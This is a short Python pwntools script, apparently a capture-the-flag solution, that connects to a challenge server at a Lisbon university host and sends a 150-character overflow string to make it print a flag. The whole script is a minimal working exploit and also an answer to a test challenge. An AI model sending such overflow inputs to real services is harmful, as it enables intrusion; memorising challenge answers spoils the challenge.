from pwn import *

LINK = 'mustard.stt.rnl.tecnico.ulisboa.pt'
PORT = 25151

s = remote(LINK, PORT)
s.sendline("a"*150)
flag = s.recvuntil(b"}").decode()
print(f"Flag: {flag}")